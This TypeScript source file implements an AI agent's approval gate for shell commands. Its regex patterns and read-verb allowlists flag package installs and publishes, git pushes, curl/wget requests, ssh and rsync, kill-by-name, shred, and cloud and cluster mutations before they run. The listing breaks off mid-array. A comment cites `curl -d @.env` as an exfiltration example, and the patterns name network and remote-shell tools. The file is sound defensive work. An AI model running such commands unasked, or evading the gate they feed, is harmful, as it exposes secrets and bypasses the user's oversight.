// Approval-gate pattern matching for the bash tool: given a command string, the labels the user
// should see before it runs. Split out of bash.ts, which is otherwise about spawning a process
// and bounding its output — a different concern, and the one that stops growing. This half is
// where every safeguard issue lands (#191, #205, #206), so it earns a file a model can read whole
// without paging past the streaming code.
//
// `detectDangerousPatterns` is the only export, and bashTool.run is its only caller.

import { execFileSync } from 'node:child_process';
import { existsSync } from 'node:fs';
import { homedir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { WORD_RE, dequote, maskQuoted, maskShellData, splitSegments, words } from './_readonly.js';
import { CARRIERS, carrierOptionValue, skipCarrier } from './_carriers.js';
import { type Heredoc, scanHeredocs, scanQuotes, stripHeredocs } from './_heredoc.js';
import { maskMarkdownData } from './_markdown.js';
import { XARGS_VALUE_FLAGS } from './_sandbox.js';

// Workflow-policy commands: not destructive (a commit is local and reversible, a push is
// recoverable), but they record or publish work, and the user generally wants to stay in the
// loop rather than have the agent do it autonomously. These funnel through the same warnings
// mechanism as the destructive patterns below — so under 'safe' auto-approve they force a
// prompt, and only explicit 'bypass' lets them run unattended. Kept as a separate constant
// from the genuinely-dangerous patterns so the safety/policy distinction stays visible.
const POLICY_PATTERNS: Array<{ re: RegExp; label: string }> = [
  { re: /\bgit\s+commit\b/, label: 'Git commit (records to version history)' },
  // Bare push; force push is also flagged separately below as a destructive pattern.
  { re: /\bgit\s+push\b/, label: 'Git push (publishes commits to remote)' },
  { re: /\bgit\s+send-email\b/, label: 'Git send-email (sends mail, outward-facing)' },
  // Outward-facing GitHub/HF actions. Scoped to the publishing subcommands here because they are
  // the ones whose label the user needs to see in these words — the rest of the coverage is the
  // read-verb allowlists (`GH_READ_VERBS`, `HF_READ_VERBS`), which flag every verb that is not a
  // read, so a blanket `gh`/`hf` match here would double-label. Remote *deletions* are
  // destructive, not policy, so they live in DANGER_PATTERNS below.
  { re: /\bgh\s+pr\s+(?:create|merge)\b/, label: 'GitHub PR create/merge (outward-facing)' },
  { re: /\bgh\s+release\s+create\b/, label: 'GitHub release create (publishes)' },
  // Also matches `hf upload-large-folder` (`\b` before the hyphen), which is the same act; both
  // spellings are in HF_VERBS_COVERED_ELSEWHERE so the generic label stays off them.
  { re: /\bhf\s+upload\b/, label: 'Hugging Face upload (publishes to hub)' },
  // Registry publishes. Same category and same irreversibility as `gh release create` above —
  // a published version is visible immediately and most registries refuse to reuse the version
  // number after an unpublish, so there is no quiet undo.
  {
    re: /\b(?:npm|pnpm|yarn|bun)\s+publish(?![\w./-])/,
    label: 'Package publish (npm/pnpm/yarn/bun)',
  },
  { re: /\bcargo\s+publish(?![\w./-])/, label: 'Package publish (cargo)' },
  { re: /\bpoetry\s+publish(?![\w./-])/, label: 'Package publish (poetry)' },
  { re: /\btwine\s+upload(?![\w./-])/, label: 'Package publish (twine)' },
  { re: /\bgem\s+push(?![\w./-])/, label: 'Package publish (gem push)' },
  { re: /\bmvn\s+deploy(?![\w./-])/, label: 'Package publish (mvn deploy)' },
  { re: /\bgradlew?\s+publish(?![\w./-])/, label: 'Package publish (gradle)' },
  {
    re: /\b(?:docker|podman)\s+push(?![\w./-])/,
    label: 'Container image push (publishes to registry)',
  },
];

// Package management at ANY scope: installs, uninstalls, and registry-fetch-and-run (npx and
// friends). Every ecosystem runs install-time scripts, so an install is arbitrary code execution
// chosen by the model, and the package it picks may be hallucinated, typosquatted, or outright
// malicious. Deliberately not limited to commands that name a package: a bare `npm install`
// builds from a manifest the model may have just edited, and a lockfile install still runs
// lifecycle scripts. The global-install patterns stay separate because those also change state
// outside the project — a global install trips both and reads as both.
// The trailing (?![\w./-]) keeps the verb a whole token, so `npm run install-hooks` and
// `cat install.md` don't read as installs.
const REMOTE_EXEC_LABEL = 'Remote package execution (npx/bunx/uvx)';

const PACKAGE_PATTERNS: Array<{ re: RegExp; label: string }> = [
  {
    re: /\b(?:npm|pnpm|bun)\s+(?:-{1,2}[\w-]+\s+)*(?:install|i|add|ci)(?![\w./-])/,
    label: 'Package install (npm/pnpm/bun)',
  },
  {
    re: /\byarn\s+(?:-{1,2}[\w-]+\s+)*(?:install|add)(?![\w./-])/,
    label: 'Package install (yarn)',
  },
  {
    re: /\b(?:pip|pip3)\s+(?:-{1,2}[\w-]+\s+)*install(?![\w./-])/,
    label: 'Python package install (pip)',
  },
  {
    re: /\bpython[\d.]*\s+-m\s+pip\s+(?:-{1,2}[\w-]+\s+)*install(?![\w./-])/,
    label: 'Python package install (pip)',
  },
  {
    re: /\buv\s+(?:pip\s+install|add|sync)(?![\w./-])/,
    label: 'Python package install (uv)',
  },
  {
    re: /\b(?:poetry|pipenv)\s+(?:install|add)(?![\w./-])/,
    label: 'Python package install (poetry/pipenv)',
  },
  { re: /\bcargo\s+add\b/, label: 'Rust package install (cargo add)' },
  { re: /\bgo\s+get\b/, label: 'Go module install (go get)' },
  {
    re: /\b(?:bundle|composer)\s+(?:install|add|require)(?![\w./-])/,
    label: 'Package install (bundler/composer)',
  },
  {
    re: /\b(?:apt|apt-get|dnf|yum|zypper|apk|choco|scoop|winget|port)\s+(?:-{1,2}[\w-]+\s+)*(?:install|add)(?![\w./-])/,
    label: 'System package install (persistent system change)',
  },
  { re: /\bpacman\s+-S[yu]*\b/, label: 'System package install (persistent system change)' },

  // Uninstalls — the mirror of an install, and just as much the user's call: the model can rip
  // out a dependency the project still needs, remove-hooks run the same arbitrary code, and the
  // system-level ones reach outside the repo entirely.
  {
    re: /\b(?:npm|pnpm|bun|yarn)\s+(?:-{1,2}[\w-]+\s+)*(?:uninstall|remove|rm|un)(?![\w./-])/,
    label: 'Package uninstall (npm/pnpm/yarn/bun)',
  },
  {
    re: /\b(?:pip|pip3)\s+(?:-{1,2}[\w-]+\s+)*uninstall(?![\w./-])/,
    label: 'Python package uninstall (pip)',
  },
  {
    re: /\bpython[\d.]*\s+-m\s+pip\s+(?:-{1,2}[\w-]+\s+)*uninstall(?![\w./-])/,
    label: 'Python package uninstall (pip)',
  },
  {
    re: /\b(?:uv|poetry|pipenv)\s+(?:tool\s+)?(?:remove|uninstall)(?![\w./-])/,
    label: 'Python package uninstall (uv/poetry/pipenv)',
  },
  {
    re: /\b(?:brew|pipx|cargo|gem|composer|bundle|go)\s+(?:uninstall|remove)(?![\w./-])/,
    label: 'Package uninstall (global tool)',
  },
  {
    re: /\b(?:apt|apt-get|dnf|yum|zypper|apk|choco|scoop|winget|port)\s+(?:-{1,2}[\w-]+\s+)*(?:uninstall|remove|purge|del)(?![\w./-])/,
    label: 'System package uninstall (persistent system change)',
  },
  { re: /\bpacman\s+-R[a-z]*\b/, label: 'System package uninstall (persistent system change)' },

  // Fetch-and-run: no install, same vector. `npx some-cli` downloads a package the model chose
  // — hallucinated or typosquatted just as easily as one it would have installed — and executes
  // it immediately, so it gets the same gate. npx/bunx are matched in `remoteExecLabel` instead,
  // since a binary the project already installed fetches nothing.
  { re: /\buvx(?![\w./-])/, label: REMOTE_EXEC_LABEL },
  {
    re: /\b(?:pnpm|yarn)\s+dlx(?![\w./-])|\bpipx\s+run(?![\w./-])/,
    label: 'Remote package execution (dlx/pipx run)',
  },
];

// Fallback for the package managers not worth enumerating (conda, mix, gcloud components, a
// project's own `make install`): any command whose verb is `install` or `uninstall`. A couple of
// leading tokens are allowed so wrappers still match (`sudo apt install`, `python -m pip
// install`), and it is only reported when no specific package pattern fired — see
// detectDangerousPatterns. Matching is per shell segment, because the verb position is what
// makes this precise: `grep -rn install src/` passes `install` as an *argument*, and the
// read-only leads below never install anything, so they are skipped outright.
//
// Position is read TWO ways, but only one of them reads every segment (#752, narrowed by #757). On
// whitespace, `GENERIC_PACKAGE_RE` counted `CFLAGS="-O2`, `-g` and `-Wall"` in `make CFLAGS="-O2 -g
// -Wall" install` as three leading tokens, so the verb landed past the budget and the install ran
// unprompted; `genericVerbWord` reads the same shape off the shell's own words, where that value is
// ONE token. The whitespace reading exists for exactly one case: `words()` DROPS a quote it cannot
// close and so SPLITS an unterminated run (`FOO="a b` reads as `FOO=`, `a`, `b`), and the extra words
// can push the verb past the budget — an under-report. Unioned with the word reading on every segment
// it was also a false-positive machine, because the other half of the same weakness is that it cuts a
// CLOSED quoted argument at the spaces inside it: `cp -r "build install" dist` is one quoted argument
// to `cp`, which `words()` reads correctly and this reading re-accepted as a verb (#757). So it is
// consulted only where `words()` actually dropped a quote — the whole difference it was paying for —
// and nowhere else. The trade: an install carried in a CLOSED quoted value, `A="make install" bash -c
// "$A"`, is now read only off words, which sees one assignment word and reports nothing. That shape
// is indistinguishable from the false positive by any test cheaper than expanding the value, which is
// `bash`'s job and not this file's. A quote-aware token PATTERN stays the rejected option: an anchored
// reader that also tolerates an unterminated quote has two viable ends per token and re-explores every
// earlier one (`GENERIC_PACKAGE_RE` ends in `install`, so a `""` run backtracks catastrophically).
// `words()` is a lexer, so it costs one linear scan.
const GENERIC_PACKAGE_RE = /^(?:\S+\s+){1,3}?(?:-{1,2}[\w-]+\s+)*(un)?install(?![\w./-])/;

// The shell's words for one segment, and where `words()` first had to DROP a quote (-1 if it never
// did). A quote it cannot close is dropped, not failed, so the only characters a word list cannot
// consume are the quotes themselves. The position matters, not just the fact: a dropped quote only
// explains a verb the whitespace reading finds AFTER it, and an apostrophe in a trailing comment
// (`mv "old install" new # it's fine`) must not license a verb read out of the closed quote before
// it. Both facts come off one pass (#794): `words()` and this used to walk `WORD_RE` separately, on
// every segment of every bash call.
interface LexedSegment {
  words: string[];
  dropped: number;
}

function lexSegment(segment: string): LexedSegment {
  const list: string[] = [];
  let dropped = -1;
  let at = 0;
  for (const m of segment.matchAll(WORD_RE)) {
    if (dropped < 0) {
      const gap = segment.slice(at, m.index).search(/["']/);
      if (gap >= 0) dropped = at + gap;
    }
    list.push(dequote(m[0]));
    at = m.index + m[0].length;
  }
  if (dropped < 0) {
    const gap = segment.slice(at).search(/["']/);
    if (gap >= 0) dropped = at + gap;
  }
  return { words: list, dropped };
}

// A flag token: the gap between the leading words and the verb.
const GENERIC_FLAG_RE = /^-{1,2}[\w-]+$/;

// A `VAR=value` operand (`make DESTDIR=/x install`) sits in the same gap: a make line carries
// several, and counted as leading words they pushed the verb past the budget.
const GENERIC_ASSIGN_RE = /^[A-Za-z_]\w*=/;

function genericVerbWord(list: string[]): 'uninstall' | 'install' | undefined {
  // 1–3 leading words, then any run of flags and assignments, then the verb.
  for (let i = 1; i <= 3 && i < list.length; i++) {
    let j = i;
    while (j < list.length && (GENERIC_FLAG_RE.test(list[j]) || GENERIC_ASSIGN_RE.test(list[j]))) {
      j++;
    }
    if (j >= list.length) break;
    if (list[j] === 'uninstall') return 'uninstall';
    if (list[j] === 'install') return 'install';
  }
  return undefined;
}

const READ_ONLY_LEAD_RE =
  /^(?:e?grep|fgrep|rg|ag|ack|find|man|which|type|whereis|cat|bat|less|more|head|tail|awk|sed|echo|printf|ls|wc|git)\b/;

// Tools whose own patterns already describe what they do. Without this, `helm uninstall app`
// falls through to the generic label and reads as "removes third-party code" — it removes a
// release from a cluster, and a misleading label is its own bug: the warning text is what the
// user reads to decide.
const SELF_COVERED_LEAD_RE = /^(?:helm|kubectl|oc|docker|podman|terraform|tofu|pulumi)\b/;

const INSTALL_LABEL = 'Install command (fetches and runs third-party code)';
const UNINSTALL_LABEL = 'Uninstall command (removes third-party code)';
// Coreutils `install` COPIES files into place and fetches nothing (#794). It still prompts — an
// install into `/etc` under sudo is exactly what the gate is for — but with a label that is true.
const FILE_INSTALL_LABEL = 'File install (copies into place)';

// What makes a verb coreutils `install` is where the word sits, not which flags or how many operands
// follow it (#794): for coreutils the word IS the command (`install -m 644 a b`, `/usr/bin/install …`,
// `sudo install …`), and for `make install` / `conda install x` / `bundle install` it is an ARGUMENT
// to the command that does the installing. A flag set would have to guess — `make -C x install -j4`
// and `conda install -m 644 numpy` carry coreutils-looking flags too — and a path-operand count would
// call `conda install numpy src` a file copy. `quoted` is the segment after its assignments and
// wrappers are stripped, so its first word is the command the shell runs.
//
// A FRAGMENT is excluded because its first word is not a command word at all: `echo "$(date) install
// later"` is cut at `install`, which is a word of the same quoted argument (#794).
function isFileInstall(read: SegmentRead, lexed: LexedSegment): boolean {
  if (read.fragment) return false;
  const first = lexed.words[0] ?? '';
  return first.slice(first.lastIndexOf('/') + 1) === 'install';
}

// One segment, with its prefix read three ways. `raw` is the segment as the shell spells it;
// `quoted` is `stripVerbPrefix`'s walk of the shell's own words; `spaced` is the older strip that
// reads an assignment as everything up to the next space. The two readers below each want two of the
// three, and every strip is a walk over the segment — so they are computed once, in `detectAtDepth`,
// rather than once per reader (#794).
interface SegmentRead {
  raw: string;
  quoted: string;
  spaced: string;
  fragment: boolean;
  outer: boolean;
}

function segmentReads(segments: VerbSegment[]): SegmentRead[] {
  const reads: SegmentRead[] = [];
  for (const { text, fragment, outer } of segments) {
    const raw = text.trim();
    if (!raw) continue;
    reads.push({
      raw,
      quoted: stripVerbPrefix(raw),
      spaced: raw.replace(VERB_PREFIX_WS_RE, ''),
      fragment,
      outer,
    });
  }
  return reads;
}

// Reads `verbSegments`' segments, so the two per-segment readers agree on what a segment is (#749).
//
// The lead is tested after the verb prefix is stripped, not on the raw segment (#757): what a
// segment runs is the command behind its assignments and wrappers, and `LANG=C grep -rn install src`
// runs `grep` — an argument, not a verb — while the raw test saw `LANG=C`, missed the read-only lead,
// and asked `grep`'s own word list for an install it never had. `stripVerbPrefix` is `verbLabels`'
// strip, so both per-segment readers agree on which command a segment runs. It skips a wrapper's
// options too (`sudo -u me grep …`), and strips `command -v x` to nothing, since that runs nothing.
//
// The VERB is still read off the raw segment as well as the stripped one: the strip brings a deep
// verb inside the budget (`env A=1 sudo time conda install numpy`) and can also move one out of it
// (`sudo install -m 644 x /etc/x` has its verb at word 1, and word 0 is past this reader by design).
// Both readings, unioned — the same rule that keeps a label at least as wide as it was.
function genericPackageLabel(reads: SegmentRead[]): string | undefined {
  let fileInstall = false;
  for (const read of reads) {
    if (
      !read.quoted ||
      READ_ONLY_LEAD_RE.test(read.quoted) ||
      SELF_COVERED_LEAD_RE.test(read.quoted)
    ) {
      continue;
    }
    const stripped = lexSegment(read.quoted);
    // Decided per segment, so a file copy in one segment cannot relabel a real install in another
    // (`make install && install -m 644 a b` is an Install, #843 review). The raw reading of this
    // segment is skipped with it: `sudo install …` has its `install` at word 1 there.
    if (isFileInstall(read, stripped)) {
      fileInstall = true;
      continue;
    }
    // A FRAGMENT names no verb of its own: its words belong to the command around the substitution,
    // which the outer reading already reads whole. Read here, `A="$(date) x" install -m 644 a b`
    // counted `x"` as a leading word and called the file copy a package install.
    if (read.fragment) continue;
    for (const { seg, lex } of read.quoted === read.raw
      ? [{ seg: read.raw, lex: stripped }]
      : [
          { seg: read.raw, lex: lexSegment(read.raw) },
          { seg: read.quoted, lex: stripped },
        ]) {
      const word = genericVerbWord(lex.words);
      // The whitespace reading only where `words()` split a quote it could not close, and only for a
      // verb that quote comes before — see above.
      const ws = lex.dropped >= 0 ? GENERIC_PACKAGE_RE.exec(seg) : null;
      const m = ws && lex.dropped < ws[0].length ? ws : undefined;
      if (word === 'uninstall' || m?.[1]) return UNINSTALL_LABEL;
      if (word === 'install' || m) return INSTALL_LABEL;
    }
  }
  return fileInstall ? FILE_INSTALL_LABEL : undefined;
}

// Cluster and container CLIs get the OPPOSITE polarity from the install patterns above, and the
// reason is the risk asymmetry. Read verbs are a small closed set; mutating verbs are a long open
// tail that grows every release. Blocklist the tail and a verb nobody enumerated runs silently —
// fails open, high cost. Allowlist the reads and a *new read verb* prompts once — fails safe,
// ~zero cost. Same file, two correct polarities.
//
// The read sets are generous on purpose. The precision argument cuts hardest here: in a
// container-heavy repo, prompting on `docker ps` trains reflexive approval, and that degrades the
// gate for `rm -rf` too. Two-token entries exist because the noun-first forms (`docker image ls`,
// `kubectl config view`) are reads while their siblings (`image rm`, `config set-context`) are not.
const CLUSTER_READ_VERBS: Record<string, readonly string[]> = {
  kubectl: [
    'get',
    'describe',
    'logs',
    'top',
    'explain',
    'version',
    'cluster-info',
    'api-resources',
    'api-versions',
    'diff',
    'events',
    'completion',
    'help',
    'config view',
    'config get-contexts',
    'config current-context',
    'auth can-i',
  ],
  docker: [
    'ps',
    'images',
    'logs',
    'inspect',
    'version',
    'info',
    'stats',
    'port',
    'diff',
    'history',
    'search',
    'help',
    'events',
    'top',
    'image ls',
    'image inspect',
    'image history',
    'container ls',
    'container inspect',
    'container logs',
    'volume ls',
    'volume inspect',
    'network ls',
    'network inspect',
    'context ls',
    'system df',
    'system info',
    'compose ps',
    'compose logs',
    'compose config',
    'compose version',
    'buildx ls',
    'buildx version',
  ],
};
CLUSTER_READ_VERBS.oc = CLUSTER_READ_VERBS.kubectl;
CLUSTER_READ_VERBS.podman = CLUSTER_READ_VERBS.docker;

// Verbs that already carry a more specific label, so the generic mutation one stays quiet rather
// than stacking a second warning on the same command.
const CLUSTER_VERBS_COVERED_ELSEWHERE: Record<string, readonly string[]> = {
  docker: ['push'],
  podman: ['push'],
};

// Global flags that consume the token after them, so `kubectl -n prod get pods` reads as `get`
// rather than as `prod` — mistaking a namespace for a subcommand would prompt on every read.
const FLAG_TAKES_VALUE = new Set([
  '-n',
  '--namespace',
  '--context',
  '--kubeconfig',
  '-o',
  '--output',
  '-f',
  '--filename',
  '-l',
  '--selector',
  '--as',
  '--token',
  '-s',
  '--server',
  '--user',
  '--cluster',
  '-H',
  '--host',
  '--config',
  '--log-level',
  '--format',
  '--filter',
  '--since',
  '--tail',
  '-e',
  '--env',
  '-v',
  '--volume',
  '-p',
  '--publish',
  '--name',
  '--network',
  '-u',
  '-w',
  '--workdir',
  '--entrypoint',
  '--label',
  '--mount',
  '--platform',
  '--request-timeout',
]);

function clusterLabel(segment: string): string | undefined {
  const tokens = segment.split(/\s+/);
  const tool = tokens[0];
  const reads = CLUSTER_READ_VERBS[tool];
  if (!reads) return undefined;
  const sub: string[] = [];
  for (let i = 1; i < tokens.length && sub.length < 2; i++) {
    const t = tokens[i];
    if (t.startsWith('-')) {
      if (FLAG_TAKES_VALUE.has(t)) i++;
      continue;
    }
    sub.push(t);
  }
  const [verb, next] = sub;
  if (!verb) return undefined;
  if (reads.includes(verb)) return undefined;
  if (next && reads.includes(`${verb} ${next}`)) return undefined;
  if (CLUSTER_VERBS_COVERED_ELSEWHERE[tool]?.includes(verb)) return undefined;
  // `docker system` and `kubectl config` are noun groups, not verbs — naming only the first
  // token would tell the user less than the command already did.
  const group = next && reads.some(r => r.startsWith(`${verb} `));
  return `Cluster/container mutation (${tool} ${group ? `${verb} ${next}` : verb})`;
}

// `gh` takes the cluster polarity for the same reason: reads are a closed set, and the writes
// (`pr edit`, `pr comment`, `issue close`, `run cancel`, every extension) are an open tail that
// act on GitHub as the user. A blocklist of the publishing verbs let `gh pr edit` and `gh pr
// comment` run unprompted — and an unflagged `gh` keeps the network under the sandbox, so nothing
// contained them either. `*` admits every verb of a read-only noun.
const GH_READ_VERBS: Record<string, readonly string[]> = {
  pr: ['view', 'list', 'diff', 'checks', 'status', 'checkout'],
  issue: ['view', 'list', 'status'],
  repo: ['view', 'list', 'clone'],
  run: ['view', 'list', 'watch', 'download'],
  workflow: ['view', 'list'],
  release: ['view', 'list', 'download'],
  gist: ['view', 'list', 'clone'],
  label: ['list'],
  cache: ['list'],
  secret: ['list'],
  variable: ['list', 'get'],
  ruleset: ['view', 'list', 'check'],
  project: ['view', 'list', 'field-list', 'item-list'],
  codespace: ['list', 'view', 'logs'],
  extension: ['list', 'search', 'browse'],
  org: ['list'],
  alias: ['list'],
  config: ['get', 'list'],
  auth: ['status'],
  'ssh-key': ['list'],
  'gpg-key': ['list'],
  search: ['*'],
  status: ['*'],
  browse: ['*'],
  help: ['*'],
  version: ['*'],
  completion: ['*'],
};

// The publishing and deleting verbs already carry their own, more specific label.
const GH_VERBS_COVERED_ELSEWHERE = ['pr create', 'pr merge', 'release create', 'repo delete'];

// `gh -R owner/repo pr view` puts the flag's value where the noun would be.
const GH_FLAG_TAKES_VALUE = new Set(['-R', '--repo', '--hostname']);

// `gh api` defaults to POST as soon as it is given a field, so the method has to be derived, not
// read off an `-X` that is usually absent.
const GH_API_FIELD_RE = /^(?:-f|-F|--field|--raw-field|--input)(?:=|$)/;

function ghLabel(segment: string): string | undefined {
  const tokens = segment.split(/\s+/);
  if (tokens[0] !== 'gh') return undefined;
  const sub: string[] = [];
  let i = 1;
  for (; i < tokens.length && sub.length < 2; i++) {
    const t = tokens[i];
    if (t.startsWith('-')) {
      if (GH_FLAG_TAKES_VALUE.has(t)) i++;
      if (t === '--version' || t === '--help' || t === '-h') return undefined;
      continue;
    }
    sub.push(t);
    if (sub[0] === 'api') break;
  }
  const [noun, verb] = sub;
  if (!noun) return undefined;
  if (noun === 'api') return ghApiLabel(tokens.slice(i + 1));
  const reads = GH_READ_VERBS[noun];
  if (reads?.includes('*')) return undefined;
  if (!verb) return reads ? undefined : `GitHub CLI action (gh ${noun} — not a known read)`;
  if (reads?.includes(verb) || GH_VERBS_COVERED_ELSEWHERE.includes(`${noun} ${verb}`)) {
    return undefined;
  }
  return `GitHub CLI action (gh ${noun} ${verb} — not a known read)`;
}

function ghApiLabel(args: string[]): string | undefined {
  let method: string | undefined;
  let hasField = false;
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a === '-X' || a === '--method') method = args[++i];
    else if (a.startsWith('--method=')) method = a.slice('--method='.length);
    else if (/^-X\w/.test(a)) method = a.slice(2);
    else if (GH_API_FIELD_RE.test(a)) hasField = true;
  }
  const m = (method?.replace(/['"]/g, '') ?? (hasField ? 'POST' : 'GET')).toUpperCase();
  return m === 'GET' || m === 'HEAD' ? undefined : `GitHub API write (gh api ${m})`;
}

// `hf` takes `gh`'s polarity, and the sandbox is what makes it load-bearing: an unflagged `hf`
// command now keeps the network (`_sandbox.ts`'s NET_VERBS), so a write verb on an unrestricted
// tail would run unprompted AND networked — the combination #265 fixed for `gh`, arrived at from
// the other end. The reads are the ones a user hands the model by name ("download this model",
// "what's in this repo", "does that Space build"): `download`, `models`/`datasets`/`spaces` `info`
// and `list`. Everything that acts on the Hub as the user is a prompt — `repos
// create|delete|delete-files|duplicate|move|settings`, `repos branch|tag`, `collections …`,
// `discussions comment|merge|close|create`, `jobs run|uv|cancel|scheduled`, `endpoints
// deploy|delete|pause|resume`, `webhooks …`, `buckets …`, `sync`, `auth login|logout|switch`,
// `skills add`, `extensions install|exec` — and so are the LOCAL mutations, which are just as much
// the user's call and just as invisible: `cache rm`/`cache prune` delete the downloads the session
// may be about to reuse. `*` admits every verb of a read-only noun, like GH_READ_VERBS.
//
// Two reads are deliberately absent. `auth list` prints stored tokens into the transcript, the same
// line that keeps `gh auth token` out (only `auth status`/`whoami` is a read). `datasets sql` hands
// its argument to DuckDB as a program: `read_csv('https://…')` is arbitrary egress and `COPY … TO`
// a write, which is why `awk` is out of the network pipe allowlist on the same reasoning.
const HF_READ_VERBS: Record<string, readonly string[]> = {
  download: ['*'],
  models: ['info', 'list', 'ls'],
  datasets: ['info', 'list', 'ls', 'parquet'],
  spaces: ['info', 'list', 'ls'],
  papers: ['info', 'list', 'ls', 'read', 'search'],
  collections: ['info', 'list', 'ls'],
  discussions: ['info', 'diff', 'list', 'ls'],
  webhooks: ['info', 'list', 'ls'],
  endpoints: ['list', 'ls', 'describe', 'catalog'],
  jobs: ['ps', 'logs', 'inspect', 'stats', 'hardware'],
  cache: ['list', 'ls', 'verify'],
  buckets: ['info', 'list', 'ls'],
  auth: ['whoami'],
  skills: ['preview'],
  extensions: ['list', 'ls', 'search'],
  env: ['*'],
  version: ['*'],
};
// The two documented aliases, spelled as the CLI spells them: `hf ext …`.
HF_READ_VERBS.ext = HF_READ_VERBS.extensions;

// Verbs that already carry their own, more specific label, so the generic one stays quiet instead
// of stacking on the same command. `upload` is a noun as well as the publishing verb, so it is
// matched on the noun alone; `repos delete` (and its `repo` alias) is the pair the destructive
// pattern above names.
const HF_VERBS_COVERED_ELSEWHERE = ['upload', 'upload-large-folder', 'repos delete', 'repo delete'];

function hfLabel(segment: string): string | undefined {
  const tokens = segment.split(/\s+/);
  if (tokens[0] !== 'hf') return undefined;
  const sub: string[] = [];
  for (let i = 1; i < tokens.length && sub.length < 2; i++) {
    const t = tokens[i];
    if (t.startsWith('-')) {
      // Unlike `gh`'s `-R owner/repo`, `hf`'s global flags take no value, so there is no noun
      // displacement to correct here and no flag table to keep.
      if (t === '--version' || t === '--help' || t === '-h') return undefined;
      continue;
    }
    sub.push(t);
  }
  const [noun, verb] = sub;
  if (!noun) return undefined;
  const reads = HF_READ_VERBS[noun];
  if (reads?.includes('*') || HF_VERBS_COVERED_ELSEWHERE.includes(noun)) return undefined;
  if (!verb) return reads ? undefined : `Hugging Face CLI action (hf ${noun} — not a known read)`;
  if (reads?.includes(verb) || HF_VERBS_COVERED_ELSEWHERE.includes(`${noun} ${verb}`)) {
    return undefined;
  }
  return `Hugging Face CLI action (hf ${noun} ${verb} — not a known read)`;
}

// Commands whose danger lives in the *verb* position, so they are matched per shell segment
// rather than anywhere in the string: both words are perfectly ordinary as arguments (`grep -rn
// curl src/`, `git log --grep pkill`), and blanket matching would fire on reads and erode the
// signal the same way a blanket `gh` match would. Matched after the leading wrappers below are
// stripped, so `sudo curl …` and `FOO=1 pkill …` still read as what they run.
const VERB_PATTERNS: Array<{ re: RegExp; label: string }> = [
  // Network egress: a request carries whatever the model chose to send off the machine (`curl -d
  // @.env`) and brings back content it then acts on. Piping that straight to a shell is worse and
  // stays flagged separately below; the fetch itself is still the user's call.
  { re: /^(?:curl|wget)(?![\w./-])/, label: 'Network request (curl/wget)' },
  // The same egress through reika's own commands (#1427), which have no approval gate of their own.
  { re: /^reika\s+(?:search|fetch)(?![\w./-])/, label: 'Network request (reika search/fetch)' },
  // Kill-by-name matches on a pattern, not a PID, so the blast radius is every process whose name
  // happens to match — the user's editor, dev server, or database, not just the agent's own run.
  { re: /^(?:pkill|killall)(?![\w./-])/, label: 'Kill processes by name (pkill/killall)' },
  // Remote access: whatever the agent does on the far side is outside this gate, outside the
  // repo, and outside anything a local sandbox could constrain — so the hop itself is the only
  // place left to ask. Coverage has to be structural, not incidental on the argument text.
  { re: /^(?:ssh|scp|sftp)(?![\w./-])/, label: 'Remote host access (ssh/scp/sftp)' },
  {
    re: /^rsync(?![\w./-]).*\s(?:rsync:\/\/|[A-Za-z0-9_.@-]+:)/,
    label: 'Remote host access (rsync)',
  },
  // The one rsync form that destroys locally too: --delete empties the destination to match the
  // source, with no `rm` anywhere in the command for the other patterns to catch.
  {
    re: /^rsync(?![\w./-]).*\s--del(?:ete(?:-[\w-]+)?)?(?![\w-])/,
    label: 'Delete-on-sync (rsync --delete)',
  },
  // Ends the session and everything else the user is running; a flailing model does emit these.
  {
    re: /^(?:reboot|shutdown|halt|poweroff)(?![\w./-])/,
    label: 'Power state change (reboot/shutdown)',
  },
  // Not destructive: flagged so an approved one runs outside the sandbox, which refuses the git
  // metadata it writes. Sandboxed, it failed after creating the branch, so a retry failed too.
  {
    re: /^git\s+(?:(?:-C|-c|--git-dir|--work-tree)\s+(?:"[^"]*"|'[^']*'|[^\s"'-]\S*)\s+|--?[\w-]+(?:=\S+)?\s+)*worktree\s+add(?![\w./-])/,
    label: 'Git worktree add (creates a checkout, may run a git hook)',
  },
  // Same reason: sandboxed, a move renamed the checkout and was then refused the pointer to it.
  {
    re: /^git\s+(?:(?:-C|-c|--git-dir|--work-tree)\s+(?:"[^"]*"|'[^']*'|[^\s"'-]\S*)\s+|--?[\w-]+(?:=\S+)?\s+)*worktree\s+(?:move|repair)(?![\w./-])/,
    label: 'Git worktree move/repair (rewrites git metadata)',
  },
  // Overwrites the bytes before unlinking, so nothing survives — not the file, not a git object.
  { re: /^shred(?![\w./-])/, label: 'Unrecoverable file wipe (shred)' },

  // Tier 2 — infra tools whose mutating verbs are a small named set, so these keep the ordinary
  // blocklist polarity; only kubectl/docker above need the inverted one.
  {
    re: /^helm\s+(?:-{1,2}[\w-]+\s+)*(?:install|upgrade|uninstall|rollback|delete)(?![\w./-])/,
    label: 'Helm release change (modifies a cluster)',
  },
  {
    re: /^(?:terraform|tofu|pulumi)\s+(?:-{1,2}[\w-]+\s+)*(?:apply|destroy|import|taint|untaint)(?![\w./-])/,
    label: 'Infrastructure change (terraform/pulumi)',
  },
  {
    re: /^(?:terraform|tofu|pulumi)\s+state\s+(?:rm|mv|push|delete)(?![\w./-])/,
    label: 'Infrastructure change (terraform/pulumi)',
  },
  // Fans out to every host in the inventory at once, so the blast radius is the fleet.
  { re: /^ansible(?:-playbook)?(?![\w./-])/, label: 'Runs across many hosts (ansible)' },
  // Cloud CLIs nest their verbs (`aws s3 rm …`, `gcloud compute instances delete …`), so the verb
  // is matched a few tokens in rather than immediately after the tool — and heroku joins them
  // with a colon (`heroku ps:scale`) rather than a space.
  {
    re: /^(?:aws|gcloud|az|flyctl|fly|vercel|netlify|heroku|doctl)(?![\w./-])(?:\s+\S+){0,6}?[\s:](?:create|delete|update|deploy|set|put|remove|rm|scale|restart|destroy)(?![\w./-])/,
    label: 'Cloud resource change (mutating cloud CLI verb)',
  },

  // Tier 4 — persistent system state: survives the turn, the session, and usually the reboot.
  {
    re: /^(?:systemctl|service)(?![\w./-])[^\n]*\b(?:start|stop|restart|reload|enable|disable|mask|unmask)(?![\w./-])/,
    label: 'Service state change (systemctl/service)',
  },
  {
    re: /^launchctl\s+(?:load|unload|bootstrap|bootout|enable|disable|kickstart|remove|start|stop|setenv)(?![\w./-])/,
    label: 'Launch agent change (launchctl)',
  },
  {
    re: /^brew\s+services\s+(?:start|stop|restart|run|cleanup)(?![\w./-])/,
    label: 'Service state change (brew services)',
  },
